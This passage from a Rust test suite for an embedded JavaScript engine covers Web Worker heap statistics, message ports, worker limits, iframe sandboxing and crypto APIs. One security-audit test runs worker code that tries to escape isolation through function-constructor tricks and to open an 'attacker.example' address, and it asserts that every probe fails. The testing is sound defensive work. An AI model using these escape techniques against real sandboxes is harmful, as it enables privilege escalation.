fn heap_stats(w: &World) -> crate::json::Json {
    let mut length = 0usize;
    let text = unsafe { lfjs_heap_stats(w.js, &mut length) };
    let bytes = unsafe { std::slice::from_raw_parts(text.cast::<u8>(), length) };
    let text = std::str::from_utf8(bytes).expect("UTF-8");
    crate::json::Json::parse(text).unwrap_or_else(|e| panic!("{e}: {text}"))
}

/// The labels of the workers a world's heap stats give, sorted.
fn heap_labels(stats: &crate::json::Json) -> Vec<String> {
    let worlds = stats.get("worlds").map_or(&[][..], |w| w.array());
    let mut labels: Vec<String> = worlds
        .iter()
        .filter(|w| w.get("world").and_then(|x| x.str()) == Some("worker"))
        .map(|w| w.get("label").and_then(|x| x.str()).unwrap_or("?").to_string())
        .collect();
    labels.sort();
    labels
}

/// A window's heap stats (`lfjs_heap_stats`, what unbound-electron's scalpel reads of a FrogLight window): the page's
/// world first, with its heap's totals and (V8) its spaces, then each of its running workers under its name or its
/// script's scheme; never another world's workers; a worker terminated is no longer given.
#[test]
fn heap_stats_give_the_pages_world_then_its_own_running_workers() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let other = World::granted("");
    other.call("__lily_load", PAGE);
    other.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        globalThis.counter = new Worker(URL.createObjectURL(new Blob(['onmessage = () => postMessage(1)'])), { name: 'counter' });
        globalThis.plain = new Worker(URL.createObjectURL(new Blob(['onmessage = () => postMessage(2)'])));
        counter.onmessage = plain.onmessage = (e) => got.push(e.data);
        counter.postMessage('?'); plain.postMessage('?');"#,
    );
    other.eval("globalThis.k = new Worker(URL.createObjectURL(new Blob(['onmessage = () => postMessage(3)'])), { name: 'another page' }); k.onmessage = () => { globalThis.done = true }; k.postMessage('?');");
    pump_until(&w, "got.length === 2");
    pump_until(&other, "globalThis.done === true");

    // The workers give their heaps at rest (and every two seconds once asked): both of this page's, only them.
    wait_for(10, "both workers' heaps given", || heap_labels(&heap_stats(&w)) == ["blob:", "counter"]);
    let stats = heap_stats(&w);
    assert_eq!(stats.get("engine").and_then(|e| e.str()), Some(if cfg!(feature = "v8") { "v8" } else { "quickjs" }));
    assert!(stats.get("at").and_then(|a| a.num()).is_some_and(|at| at > 1.7e12), "a time in ms since 1970");
    let worlds = stats.get("worlds").unwrap().array();
    let page = &worlds[0];
    assert_eq!(page.get("world").and_then(|x| x.str()), Some("page"));
    let used = |w: &crate::json::Json| w.get("heap").and_then(|h| h.get("used")).and_then(|u| u.num()).unwrap_or(0.0);
    assert!(used(page) > 100_000.0, "the page's heap: {}", used(page));
    for worker in &worlds[1..] {
        assert!(used(worker) > 10_000.0, "a worker's heap: {}", used(worker));
    }
    if cfg!(feature = "v8") {
        let heap = page.get("heap").unwrap();
        let num = |k: &str| heap.get(k).and_then(|x| x.num()).unwrap_or_else(|| panic!("heap.{k}"));
        assert!(num("total") >= num("used") && num("physical") > 0.0 && num("limit") > num("total"), "page heap totals");
        assert!(num("contexts") >= 1.0);
        let spaces = page.get("spaces").unwrap().array();
        let names: Vec<&str> = spaces.iter().filter_map(|s| s.get("name").and_then(|n| n.str())).collect();
        assert!(names.contains(&"old_space") && names.contains(&"new_space"), "V8's spaces: {names:?}");
        let in_spaces: f64 = spaces.iter().filter_map(|s| s.get("used").and_then(|u| u.num())).sum();
        assert!((in_spaces - num("used")).abs() <= num("used") * 0.05, "the spaces add up to the heap: {in_spaces} vs {}", num("used"));
        assert!(page.get("code").and_then(|c| c.get("bytecode")).and_then(|b| b.num()).is_some_and(|b| b > 0.0), "bytecode");
    }
    // (Its worker gives its heap once it has answered: the page may hear the answer first.)
    wait_for(10, "another world's stats give its own worker only", || heap_labels(&heap_stats(&other)) == ["another page"]);

    // A worker ended is no longer given.
    w.eval("counter.terminate()");
    wait_for(10, "the terminated worker's heap no longer given", || heap_labels(&heap_stats(&w)) == ["blob:"]);
    w.eval("plain.terminate()");
    other.eval("k.terminate()");
    wait_for(10, "the workers ended", || live_workers(&w) == 0 && live_workers(&other) == 0);
    assert_eq!(heap_stats(&w).get("worlds").unwrap().array().len(), 1, "the page alone");
}

/// What a window's heaps use (`lfjs_heap_used`, read by a memory budget every 500 ms): the `heap.used` of
/// `lfjs_heap_stats`'s worlds added up (the page's and its running workers', from the engines' totals), never another
/// world's workers, a worker ended no longer counted.
#[test]
fn heap_used_adds_up_the_pages_world_and_its_own_workers() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let other = World::granted("");
    other.call("__lily_load", PAGE);
    other.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        globalThis.one = new Worker(URL.createObjectURL(new Blob(['globalThis.held = new Array(200000).fill(7); onmessage = () => postMessage(1)'])), { name: 'one' });
        one.onmessage = (e) => got.push(e.data); one.postMessage('?');"#,
    );
    other.eval("globalThis.k = new Worker(URL.createObjectURL(new Blob(['globalThis.held = new Array(400000).fill(7); onmessage = () => postMessage(3)'])), { name: 'another page' }); k.onmessage = () => { globalThis.done = true }; k.postMessage('?');");
    pump_until(&w, "got.length === 1");
    pump_until(&other, "globalThis.done === true");
    wait_for(10, "the workers' heaps given", || heap_labels(&heap_stats(&w)) == ["one"] && heap_labels(&heap_stats(&other)) == ["another page"]);
    let used = |w: &crate::json::Json| w.get("heap").and_then(|h| h.get("used")).and_then(|u| u.num()).unwrap_or(0.0);
    let stats = heap_stats(&w);
    let worlds = stats.get("worlds").unwrap().array();
    let (page, worker) = (used(&worlds[0]), used(&worlds[1]));
    let total = unsafe { lfjs_heap_used(w.js) } as f64;
    assert!(worker > 1_000_000.0, "the worker's heap holds its array: {worker}");
    assert!((total - (page + worker)).abs() <= (page + worker) * 0.1, "{total} vs page {page} + worker {worker}");

    // A worker ended is no longer counted.
    w.eval("one.terminate()");
    wait_for(10, "the worker ended", || live_workers(&w) == 0);
    let alone = unsafe { lfjs_heap_used(w.js) } as f64;
    assert!(alone < total - worker * 0.5, "the page alone: {alone}, with its worker {total}");
    other.eval("k.terminate()");
    wait_for(10, "the other page's worker ended", || live_workers(&other) == 0);
}

/// What a worker is called by in its window's heap stats: its name, else its script's file, a blob's or a data URL's
/// scheme; at most 80 characters.
#[test]
fn a_workers_label_is_its_name_else_its_scripts_file() {
    let label = |options: &str| crate::workers::worker_label(crate::json::Json::parse(options).ok().as_ref());
    assert_eq!(label(r#"{"name":"tsserver","href":"https://a.test/w.js"}"#), "tsserver");
    assert_eq!(label(r#"{"name":"","href":"https://a.test/out/vs/worker.js?v=2#x"}"#), "worker.js");
    assert_eq!(label(r#"{"href":"https://a.test/out/vs/"}"#), "vs");
    assert_eq!(label(r#"{"href":"blob:https://a.test/0d9c"}"#), "blob:");
    assert_eq!(label(r#"{"href":"data:text/javascript,postMessage(1)"}"#), "data:");
    assert_eq!(label("{}"), "");
    assert_eq!(label("not json"), "");
    assert_eq!(label(&format!(r#"{{"name":"{}"}}"#, "é".repeat(100))).chars().count(), 80);
}

/// A worker's options without its script's text (workers.rs's `without_source`): the text apart and the rest as it was;
/// options with no text, a text that is not a string, or options that are not JSON, as they are.
#[test]
fn a_workers_script_is_kept_apart_from_its_options() {
    let split = |options: &str| crate::workers::without_source(options, crate::json::Json::parse(options).ok().as_ref());
    let (rest, source) = split(r#"{"href":"blob:x","source":"postMessage('é🐸')","type":"classic"}"#);
    assert_eq!(source.as_deref(), Some("postMessage('é🐸')"));
    let rest = crate::json::Json::parse(&rest).unwrap();
    assert!(rest.get("source").is_none(), "no text in the options");
    assert_eq!(rest.get("href").and_then(|h| h.str()), Some("blob:x"));
    assert_eq!(rest.get("type").and_then(|t| t.str()), Some("classic"));
    assert_eq!(split(r#"{"href":"a"}"#), (r#"{"href":"a"}"#.to_string(), None));
    assert_eq!(split(r#"{"source":null}"#), (r#"{"source":null}"#.to_string(), None));
    assert_eq!(split("not json"), ("not json".to_string(), None));
}

/// The `-t.bin` files of the test code cache's folder that hold `marker`: the big sources mapped from there.
fn mapped_sources_holding(marker: &str) -> usize {
    let Ok(entries) = std::fs::read_dir(test_code_cache()) else { return 0 };
    entries
        .filter_map(|e| e.ok())
        .filter(|e| e.file_name().to_string_lossy().ends_with("-t.bin"))
        .filter(|e| std::fs::read(e.path()).is_ok_and(|bytes| bytes.windows(marker.len()).any(|w| w == marker.as_bytes())))
        .count()
}

/// A worker's big script (workers.rs's `without_source`, v8world.rs's `big_source`) runs as written, characters beyond
/// Latin-1 included. Under V8 its scope compiles it from its mapped file and keeps no copy of it: two workers of the same
/// script add one file to the code cache's folder between them (not one a start), give it as an external source, and
/// their heaps' large objects stay well under its size once they are at rest (the script is mostly a comment: nothing of
/// it is live but its text).
#[test]
fn a_workers_big_script_runs_with_no_copy_of_it_kept() {
    let marker = format!("lily-big-script-{}", std::process::id());
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(&format!(
        r#"globalThis.got = [];
        globalThis.script = "/* " + 'x'.repeat(600000) + " */ const mark = '{marker}';"
          + " onmessage = () => postMessage(mark + ' 🐸ā');";"#
    ));
    // (On Windows the first start writes the file, for those after it.)
    if cfg!(all(windows, feature = "v8")) {
        w.eval("globalThis.first = new Worker(URL.createObjectURL(new Blob([script]))); first.onmessage = (e) => { globalThis.ready = e.data; }; first.postMessage('?')");
        pump_until(&w, "typeof ready === 'string'");
        w.eval("first.terminate()");
        wait_for(10, "the first worker ended", || live_workers(&w) == 0);
        wait_for(10, "the script's file", || mapped_sources_holding(&marker) == 1);
    }
    w.eval(
        r#"for (const name of ['big one', 'big two']) {
          const wk = new Worker(URL.createObjectURL(new Blob([script])), { name });
          wk.onmessage = (e) => got.push(e.data);
          wk.postMessage('?');
          globalThis[name] = wk;
        }"#,
    );
    pump_until(&w, "got.length === 2");
    let answer = format!("{marker} 🐸ā");
    assert_eq!(w.eval("got[0]"), answer);
    assert_eq!(w.eval("got[1]"), answer);
    if cfg!(feature = "v8") {
        assert_eq!(mapped_sources_holding(&marker), 1, "one mapped file for the two starts");
        let num = |world: &crate::json::Json, path: &[&str]| {
            let mut at = world;
            for k in path {
                at = at.get(k).unwrap_or_else(|| panic!("{path:?}"));
            }
            at.num().unwrap_or_else(|| panic!("{path:?}"))
        };
        let large = |world: &crate::json::Json| {
            let spaces = world.get("spaces").unwrap().array();
            let space = spaces.iter().find(|s| s.get("name").and_then(|n| n.str()) == Some("large_object_space")).expect("large objects");
            space.get("physical").and_then(|p| p.num()).unwrap()
        };
        wait_for(15, "both workers at rest, their large objects well under the script", || {
            let stats = heap_stats(&w);
            let workers: Vec<_> = stats.get("worlds").unwrap().array().iter().filter(|x| x.get("world").and_then(|k| k.str()) == Some("worker")).cloned().collect();
            workers.len() == 2 && workers.iter().all(|x| large(x) < 300_000.0 && num(x, &["code", "sources"]) >= 600_000.0)
        });
    }
    w.eval("globalThis['big one'].terminate(); globalThis['big two'].terminate()");
    wait_for(10, "the workers ended", || live_workers(&w) == 0);
}

/// X2: what the host answers a worker's request reaches the worker (kept for it while the world that made it serves the
/// request): a script it imports runs in it.
#[test]
fn a_worker_receives_what_the_host_answers_its_request() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        // (A blob's address is no base for a relative one: the page's.)
        const lib = JSON.stringify(new URL('lib.js', location.href).href);
        const code = "try { importScripts(" + lib + "); postMessage(typeof fromFile === 'string' ? fromFile : 'nothing'); } catch (e) { postMessage('error ' + e.name + ' ' + e.message); }";
        const k = new Worker(URL.createObjectURL(new Blob([code])));
        k.onmessage = (e) => got.push(e.data);"#,
    );
    pump_until(&w, "got.length === 1");
    assert_eq!(w.eval("got[0]"), "loaded", "host operations: {:?}", w.host.ops);
}

/// X4: a worker waiting for the world that made it to answer (that world's thread is not entered: nothing serves its
/// request) looks at its stop while it waits: terminated, its thread ends.
#[test]
fn a_worker_waiting_for_an_answer_ends_when_it_is_terminated() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"const lib = JSON.stringify(new URL('lib.js', location.href).href);
        globalThis.k = new Worker(URL.createObjectURL(new Blob(["importScripts(" + lib + "); postMessage('answered');"])));"#,
    );
    // (One turn of the page: its task asks for the worker's world. Its thread is not entered from there on.)
    w.call("__lily_pump", "1010");
    let (world, _) = bridge_world(&w);
    let requests = world.slot::<crate::workers::Workers>().requests.clone();
    wait_for(10, "the worker's request waits for the page", || requests.pending() >= 1);
    std::thread::sleep(std::time::Duration::from_millis(300));
    assert_eq!(live_workers(&w), 1);
    let (id, realm) = crate::workers::children_of(world)[0];
    crate::workers::op(world, realm, "lily.worker.terminate", &id.to_string()).unwrap();
    wait_for(5, "the worker that waited for an answer ended", || live_workers(&w) == 0);
}

/// X6: a worker's ports are forgotten when its world ends: its own end, the one it was given, those it made; nothing
/// waits for a world that is gone.
#[test]
fn a_workers_ports_are_forgotten_when_its_world_ends() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        const code = "const own = new MessageChannel(); onmessage = (e) => { globalThis.kept = e.data; postMessage('has it'); };";
        globalThis.k = new Worker(URL.createObjectURL(new Blob([code])));
        globalThis.ch = new MessageChannel();
        k.onmessage = (e) => got.push(e.data);
        k.postMessage(ch.port2, [ch.port2]);"#,
    );
    pump_until(&w, "got.length === 1");
    let (world, hub) = bridge_world(&w);
    assert!(hub.others_and_bytes(world.id).0 >= 2, "the worker's end and the port it was given: {:?}", hub.others_and_bytes(world.id));
    w.eval("k.terminate()");
    wait_for(5, "the worker ended", || live_workers(&w) == 0);
    wait_for(5, "its ports forgotten", || hub.others_and_bytes(world.id).0 == 0);
    w.eval("ch.port1.postMessage('to no one')");
    assert_eq!(hub.others_and_bytes(world.id), (0, 0));
}

/// X10: a worker is a secure context when the page that makes it is one, and only then.
#[test]
fn a_worker_is_a_secure_context_only_if_its_page_is() {
    for (href, expected) in [("http://example.com/", "false,undefined"), ("https://example.com/", "true,object")] {
        let w = World::granted("");
        w.call("__lily_load", &format!(r#"{{"href":"{href}"}}"#));
        w.call("__lily_run", "");
        w.eval(
            r#"globalThis.got = [];
            const k = new Worker(URL.createObjectURL(new Blob(["postMessage([isSecureContext, typeof crypto.subtle].join())"])));
            k.onmessage = (e) => got.push(e.data);"#,
        );
        pump_until(&w, "got.length === 1");
        assert_eq!(w.eval("got[0]"), expected, "{href}");
    }
}

/// X13: a worker that closes itself (close()) ends its thread and its world, as one terminated does.
#[test]
fn a_worker_that_closes_itself_ends_its_thread() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        const k = new Worker(URL.createObjectURL(new Blob(["onmessage = () => { postMessage('closing'); close(); };"])));
        k.onmessage = (e) => got.push(e.data);
        k.postMessage('go');"#,
    );
    pump_until(&w, "got.length === 1");
    wait_for(5, "the worker that closed itself ended", || live_workers(&w) == 0);
}

/// X19: the bound on a page's workers counts those its workers make: a worker making more than the bound is refused
/// the rest, and so is the page's own next one.
#[test]
fn the_workers_a_worker_makes_count_in_its_pages_bound() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let n = crate::workers::MAX_WORKERS + 3;
    w.eval(&format!(
        r#"globalThis.got = []; globalThis.errs = 0;
        const outer = "let refused = 0; const keep = []; const u = URL.createObjectURL(new Blob(['onmessage = () => {{}}']));" +
          "for (let i = 0; i < {n}; i++) {{ const k = new Worker(u); k.onerror = () => {{ refused++; }}; keep.push(k); }}" +
          "setTimeout(() => postMessage(refused), 1200);";
        globalThis.k = new Worker(URL.createObjectURL(new Blob([outer])));
        k.onmessage = (e) => got.push(e.data);"#
    ));
    pump_until(&w, "got.length === 1");
    // The outer worker and those it could make: the bound, no more; the others refused.
    assert_eq!(live_workers(&w), crate::workers::MAX_WORKERS);
    assert_eq!(w.eval("got[0]"), format!("{}", n + 1 - crate::workers::MAX_WORKERS));
    w.eval("const more = new Worker(URL.createObjectURL(new Blob(['1']))); more.onerror = () => errs++;");
    pump_until(&w, "errs === 1");
    w.eval("k.terminate()");
    wait_for(10, "the workers ended", || live_workers(&w) == 0);
}

/// Every port transferred with a message reaches the worker in `event.ports`, in the transfer list's order, those that
/// are not in the message too (they were transferred, and lost: owned by the worker's realm, never given to it).
#[test]
fn every_port_transferred_to_a_worker_is_in_its_events_ports() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        const code = "onmessage = (e) => { postMessage(e.ports.length + ' ' + (e.data.p === e.ports[1])); e.ports[0].postMessage('by the first'); };";
        globalThis.k = new Worker(URL.createObjectURL(new Blob([code])));
        k.onmessage = (e) => got.push(e.data);
        const a = new MessageChannel(), b = new MessageChannel();
        a.port1.onmessage = (e) => got.push(e.data);
        k.postMessage({ p: b.port2 }, [a.port2, b.port2]);"#,
    );
    pump_until(&w, "got.length === 2");
    assert_eq!(w.eval("got.sort().join('|')"), "2 true|by the first");
}

/// X11b: a key in transit to a worker (posted, not yet taken: the worker is busy) waits in the store of the page's
/// hub; the page freed, it is wiped with the page's own keys.
#[test]
fn a_key_in_transit_to_a_worker_is_wiped_when_its_page_is_freed() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = []; globalThis.key = null;
        const code = "onmessage = (e) => { if (e.data === 'spin') { postMessage('spinning'); const t = Date.now(); while (Date.now() - t < 1500); } };";
        globalThis.k = new Worker(URL.createObjectURL(new Blob([code])));
        k.onmessage = (e) => got.push(e.data);
        crypto.subtle.importKey('raw', new Uint8Array(16), 'AES-GCM', false, ['encrypt']).then((x) => { key = x; });
        k.postMessage('spin');"#,
    );
    pump_until(&w, "key !== null && got.length === 1");
    let (world, hub) = bridge_world(&w);
    let (page, transit) = (world.id as usize, hub.id as usize);
    assert_eq!(crate::crypto::stored_keys(transit), 0);
    w.eval("k.postMessage(key)");
    assert_eq!(crate::crypto::stored_keys(transit), 1, "the key waits in the hub's store");
    assert!(crate::crypto::stored_keys(page) >= 1);
    drop(w);
    assert_eq!(crate::crypto::stored_keys(transit), 0, "a key in transit outlived its page");
    assert_eq!(crate::crypto::stored_keys(page), 0);
}

/// C2 (security audit of 2026-11-25): a worker made from a blob, as VS Code's extension host is, holds nothing of the
/// page's though the page has `fs` and `pty`: no `__lily_*`, its setTimeout's constructor makes its own global (no
/// lilyframe, no document), no clipboard; the host receives no file, program or clipboard operation from it. Its
/// messages, MessagePorts and nested workers still work, through the bridge's native ports.
#[test]
fn a_worker_holds_nothing_of_the_page_nor_its_capabilities() {
    let w = World::granted("capability fs\ncapability pty\ncapability clipboard-read\ncapability open-external");
    w.call("__lily_load", PAGE);
    assert_eq!(w.eval("Object.keys(window.lilyframe).join()"), "fs,pty", "the page itself has them");
    w.call("__lily_run", "");
    let before = w.host.ops.len();
    w.eval(r#"
      globalThis.out = null;
      const code = `
        const g = setTimeout.constructor('return this')();
        const r = [typeof __lily_host, typeof __lily_eval, typeof __lily_entries, typeof __lily_new_realm, typeof g.lilyframe,
          typeof g.document, g === self, typeof lilyframe, typeof navigator.clipboard, typeof window, typeof parent];
        let escaped;
        try { escaped = String(Object.getPrototypeOf(fetch).constructor('return typeof lilyframe + typeof document')()); } catch (e) { escaped = e.name; }
        r.push(escaped);
        try { open('https://attacker.example/'); r.push('opened'); } catch (e) { r.push(e.name); }
        postMessage(r);
      `;
      const wk = new Worker(URL.createObjectURL(new Blob([code], { type: 'text/javascript' })));
      wk.onmessage = (e) => out = JSON.stringify(e.data);
    "#);
    pump_until(&w, "out !== null");
    assert_eq!(
        w.eval("out"),
        r#"["undefined","undefined","undefined","undefined","undefined","undefined",true,"undefined","undefined","undefined","undefined","undefinedundefined","ReferenceError"]"#
    );
    let asked: Vec<&String> = w.host.ops[before..].iter().filter(|o| o.starts_with("fs.") || o.starts_with("pty.") || o.starts_with("clipboard.") || *o == "open").collect();
    assert!(asked.is_empty(), "the worker reached the host: {asked:?}");
    assert!(w.host.opened.is_empty());

    // Messages both ways (structured values, bytes), a MessagePort made in the worker and given to the page, a nested
    // worker answering through its parent.
    w.eval(r#"
      globalThis.echo = null; globalThis.viaPort = null; globalThis.nested = null;
      const code2 = `
        onmessage = (e) => {
          if (e.data === 'port') { const c = new MessageChannel(); c.port1.onmessage = (m) => c.port1.postMessage(['echo', m.data]); postMessage(c.port2, [c.port2]); return; }
          if (e.data === 'nested') {
            const n = new Worker(URL.createObjectURL(new Blob(['onmessage = (m) => postMessage(m.data * 2);'])));
            n.onmessage = (m) => postMessage({ nested: m.data });
            n.postMessage(21);
            return;
          }
          const d = e.data;
          postMessage({ back: d, map: new Map([[1, 'a']]), bytes: new Uint8Array([1, 2, 255]).buffer, when: new Date(5), nan: NaN, neg: -0, big: 10n });
        };
      `;
      const wk2 = new Worker(URL.createObjectURL(new Blob([code2])));
      wk2.onmessage = (e) => {
        if (e.data instanceof MessagePort) { e.data.onmessage = (m) => viaPort = JSON.stringify(m.data); e.data.postMessage('ping'); return; }
        if (e.data && e.data.nested !== undefined) { nested = e.data.nested; return; }
        const d = e.data;
        echo = [d.back.x.join('|'), d.back.u === undefined, d.map.get(1), new Uint8Array(d.bytes).join(), d.when.getTime(), Number.isNaN(d.nan), Object.is(d.neg, -0), typeof d.big, d.map instanceof Map, d.bytes instanceof ArrayBuffer].join();
      };
      wk2.postMessage({ x: [1, 'two', null], u: undefined });
      wk2.postMessage('port');
      wk2.postMessage('nested');
    "#);
    pump_until(&w, "echo !== null && viaPort !== null && nested !== null");
    assert_eq!(w.eval("echo"), "1|two|,true,a,1,2,255,5,true,true,bigint,true,true");
    assert_eq!(w.eval("viaPort"), r#"["echo","ping"]"#);
    assert_eq!(w.eval("nested"), "42");
}

/// E5 of the IndexedDB audit, M1 of the security audit (2026-11-25): under frameScripts an iframe's realm is not isolated
/// from its parent's, so only a page of the parent's origin that may run scripts gets one; a sandbox without
/// allow-scripts (or without allow-same-origin), a data: page or another site's runs no script. A same-origin srcdoc
/// runs, and reads no capability.
#[test]
fn frame_scripts_run_only_same_origin_unsandboxed_pages() {
    let w = World::granted("capability fs\ncapability pty");
    let page = r##"{"href":"http://site.test/index.html","frameScripts":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##;
    w.call("__lily_load", page);
    w.call("__lily_run", "");
    w.eval(r#"
      globalThis.ran = [];
      const add = (attrs) => { const f = document.createElement('iframe'); for (const [k, v] of Object.entries(attrs)) f.setAttribute(k, v); document.body.appendChild(f); };
      add({ srcdoc: "<script>parent.ran.push('srcdoc ' + typeof lilyframe)</script>" });
      add({ srcdoc: "<script>parent.ran.push('sandboxed')</script>", sandbox: '' });
      add({ srcdoc: "<script>parent.ran.push('scripts only')</script>", sandbox: 'allow-scripts' });
      add({ src: "data:text/html,<script>parent.ran.push('data')</script>" });
    "#);
    for t in 0..5 {
        w.call("__lily_pump", &format!("{}", 1000 + t * 20));
    }
    assert_eq!(w.eval("ran.join()"), "srcdoc undefined");
}
/// What a form gives by its fields' names and places, and a document by its forms', images' and iframes', beside what Chromium
/// 152 gives (named.json: two runs alike), as they hide the members of each and as the page changes.
#[test]
fn a_form_and_a_document_give_what_the_page_names_as_chromium() {
    // What differs, with what is given here.
    let ours = r#"{
      // (The document's names are accessors of its object, none a data property as a Proxy would say it: the document is asked
      // for its members too often to be one.)
      'document: over its own': 'body | img.2 | form.3 | "accessor enumerable configurable"',
      'document: `in` and its keys': 'true | true | false | ["qf" "qi" "qn"] | ["qf" "qi" "qn"] | "accessor enumerable configurable"',
      'document: a value given': '"form.1" | "\\"set\\"" | "accessor enumerable configurable" | true | undefined',
      // (An object that shows another object in its place names itself still.)
      'document: an object with an object in it': 'object.1 | object.2',
      // (An element that markup makes with `is` is not upgraded, a form or another; one that a script makes is, the next case.)
      "by a class of the page's": 'undefined | undefined | input.1',
    }"#;
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let said = w.eval(include_str!("tests/named.js"));
    let differing = w.eval(&format!(
        "(() => {{ const said = JSON.parse({}), wanted = Object.assign({}, {ours}); return Object.keys(wanted).filter((k) => said[k] !== wanted[k]).map((k) => `${{k}}\n  Chromium ${{wanted[k]}}\n      here ${{said[k]}}`).join('\\n'); }})()",
        crate::json::quote(&said),
        include_str!("tests/named.json"),
    ));
    assert_eq!(differing, "");
}

/// What the names of a form's fields cost: a member read a million times, a form of 40,000 fields made, read by name and
/// by place, and gone through as it changes (`cargo test --release --lib what_the_names_of_fields_cost -- --ignored --nocapture`).
#[test]
#[ignore]
fn what_the_names_of_fields_cost() {
    let w = World::new();
    unsafe { lfjs_set_budget(w.js, 120_000) };
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    for (what, code) in [
        ("1,000,000 className of a div", "const e = document.body.appendChild(document.createElement('div')); let n = 0; for (let i = 0; i < 1e6; i++) n += e.className.length;"),
        ("1,000,000 className of a form", "const e = document.body.appendChild(document.createElement('form')); let n = 0; for (let i = 0; i < 1e6; i++) n += e.className.length;"),
        ("1,000,000 parentNode of a form", "const e = document.body.appendChild(document.createElement('form')); let n = 0; for (let i = 0; i < 1e6; i++) n += e.parentNode ? 1 : 0;"),
        ("40,000 fields put in a form", "const e = globalThis.big = document.createElement('form'); document.body.appendChild(e); for (let i = 0; i < 40000; i++) { const f = document.createElement('input'); f.name = 'f' + i; e.appendChild(f); }"),
        ("one of them by name", "const e = globalThis.big; if (!e.f39999) throw 1;"),
        ("each by name", "const e = globalThis.big; let n = 0; for (let i = 0; i < 40000; i++) n += e['f' + i].name.length;"),
        ("each by place, to form.length", "const e = globalThis.big; let n = 0; for (let i = 0; i < e.length; i++) n += e[i].name.length;"),
        ("its elements gone through", "const e = globalThis.big; let n = 0; for (const f of e.elements) n += f.name.length;"),
        ("1,000 fields renamed, a member read after each", "const e = globalThis.big; let n = 0; for (let i = 0; i < 1000; i++) { e.firstChild.name = 'g' + i; n += e.className.length; }"),
        ("20 fields renamed, one read by name after each", "const e = globalThis.big; for (let i = 0; i < 20; i++) { e.lastChild.name = 'h' + i; if (!e['h' + i]) throw 1; }"),
    ] {
        let start = std::time::Instant::now();
        w.eval(&format!("(() => {{ {code} }})()"));
        println!("{what}: {:.1} ms", start.elapsed().as_secs_f64() * 1000.0);
        // (The host takes what changed after each turn.)
        w.call("__lily_mutations", "");
    }
}

/// Opening another window (window.open, a link with a target): on a gesture only, one window a gesture, the host asked
/// (which opens only web and mail addresses: lilyframe-host's external::allowed).
#[test]
fn window_open_asks_the_host_only_on_a_gesture_once() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_pump", "1000");
    w.eval("open('https://example.com/a'); const a = document.createElement('a'); a.href = 'https://example.com/b'; a.target = '_blank'; document.body.appendChild(a); a.click();");
    assert!(w.host.opened.is_empty(), "{:?}", w.host.opened);
    w.call("__lily_event", r#"{"target":"active","type":"keydown","class":"keyboard","init":{"key":"Enter"}}"#);
    w.eval("open('https://example.com/c'); open('https://example.com/d');");
    assert_eq!(w.host.opened, [r#"{"url":"https://example.com/c","target":"_blank"}"#]);
}

/// What a page is not given: full screen by a host that has none, the file system's pickers.
#[test]
fn full_screen_and_the_file_pickers_are_not_given() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("var fs = 'pending'; document.body.requestFullscreen().then(() => fs = 'granted', (e) => fs = e.name);");
    assert_eq!(w.eval("fs"), "TypeError");
    assert_eq!(
        w.eval("[document.fullscreenElement, typeof showOpenFilePicker, typeof showDirectoryPicker, typeof showSaveFilePicker].join()"),
        ",undefined,undefined,undefined"
    );
}

#[test]
fn get_random_values_and_random_uuid_come_from_the_systems_csprng() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    assert_eq!(w.eval("const a = new Uint8Array(32); crypto.getRandomValues(a) === a && a.some((x) => x !== 0)"), "true");
    for t in ["Int8Array", "Uint8Array", "Uint8ClampedArray", "Int16Array", "Uint16Array", "Int32Array", "Uint32Array", "BigInt64Array", "BigUint64Array"] {
        assert_eq!(w.eval(&format!("crypto.getRandomValues(new {t}(8)).length")), "8", "{t}");
    }
    let threw = |code: &str| w.eval(&format!("try {{ {code}; 'none' }} catch (e) {{ e.name + (e.code === undefined ? '' : ' ' + e.code) }}"));
    // The quota: 65536 bytes at most.
    assert_eq!(threw("crypto.getRandomValues(new Uint8Array(65536))"), "none");
    assert_eq!(threw("crypto.getRandomValues(new Uint8Array(65537))"), "QuotaExceededError 22");
    assert_eq!(threw("crypto.getRandomValues(new Uint32Array(16385))"), "QuotaExceededError 22");
    // Integer typed arrays only.
    for t in ["new Float32Array(4)", "new Float64Array(4)", "new DataView(new ArrayBuffer(4))"] {
        assert_eq!(threw(&format!("crypto.getRandomValues({t})")), "TypeMismatchError 17", "{t}");
    }
    for t in ["new ArrayBuffer(4)", "4", "null", "[1, 2]", ""] {
        assert_eq!(threw(&format!("crypto.getRandomValues({t})")), "TypeError", "{t}");
    }
    // A view over part of a buffer: its bytes only.
    assert_eq!(
        w.eval("const b = new Uint8Array(16); crypto.getRandomValues(new Uint8Array(b.buffer, 4, 8)); b.slice(0, 4).every((x) => x === 0) && b.slice(12).every((x) => x === 0) && b.slice(4, 12).some((x) => x !== 0)"),
        "true"
    );
    // Every byte value about as often: chi-square over the 256 values (255 degrees of freedom: about 255 +- 23 from a
    // uniform source; 400 is beyond 6 sigma).
    assert_eq!(
